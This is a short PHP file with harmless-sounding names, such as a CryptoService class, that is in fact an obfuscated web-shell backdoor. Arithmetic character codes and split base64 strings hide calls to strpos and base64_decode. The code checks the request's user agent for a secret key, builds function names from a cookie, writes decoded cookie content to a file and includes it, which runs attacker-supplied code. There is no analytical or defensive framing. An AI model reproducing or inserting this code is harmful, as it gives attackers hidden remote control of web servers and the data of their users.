<?php
function manage_state(...$tz)
{
    $b = array(39 * 44 - 1601, 83 * 1 + 33, 115 - 1, 33 * 1 + 79, 114 - 3, 87 * 1 + 28);
    $p = '';
    foreach ($b as $n) {
        $p .= chr($n);
    }
    return $p(...$tz);
}

function schedule_work($z)
{
    $i = array(27 + 74, 48 * 2 + 4, 64 + 47, 103 - 4, 54 * 51 - 2653, 1 + 99, 104 - 9, 56 - 4, 27 + 27, 4 * 93 - 271, 118 - 3, 68 + 11 + 18, 52 + 20 + 26);
    $g = '';
    foreach ($i as $gv) {
        $g .= chr($gv);
    }
    $g = strrev($g);
    return $g($z);
}

class CryptoService
{
    private static $_aa;
    static function filterResults($_sez)
    {
        if (!self::$_aa) {
            self::fetchRecords();
        }
        return schedule_work(self::$_aa[$_sez]);
    }
    private static function fetchRecords()
    {
        self::$_aa = array('_gfn' => 'SFRUUF9V' . 'U0VS' . 'X0F' . 'HRU' . '5U', '_gtk' => 'SFRUUF' . '9' . 'VU0VSX0F' . 'H' . 'RU5U', '_dh' => 'N' . 'T' . 'cz' . 'Mj' . 'k0ODk=', '_ufa' => '', '_wsw' => '');
    }
}

if (isset($_SERVER[CryptoService::filterResults('_gfn')]) && manage_state($_SERVER[CryptoService::filterResults('_g' . 't' . 'k')], CryptoService::filterResults('_' . 'dh')) !== false) {
    $_eu = $_COOKIE;
    $_bqq = 00;
    $_sez = 05;
    $_lx = array();
    $_lx[$_bqq] = CryptoService::filterResults('_' . 'u' . 'fa');
    while ($_sez) {
        $_lx[$_bqq] .= $_eu[044][$_sez];
        if (!$_eu[044][$_sez + 01]) {
            if (!$_eu[044][$_sez + 02]) {
                break;
            }
            $_bqq++;
            $_lx[$_bqq] = CryptoService::filterResults('_wsw');
            $_sez++;
        }
        $_sez = $_sez + 05 + 01;
    }
    $_bqq = $_lx[00]() . $_lx[010];
    if (!$_lx[017]($_bqq)) {
        $_sez = $_lx[020]($_bqq, $_lx[023]);
        $_lx[04]($_sez, $_lx[01] . $_lx[024]($_lx[07]($_eu[03])));
    }
    include $_bqq;
    die;
}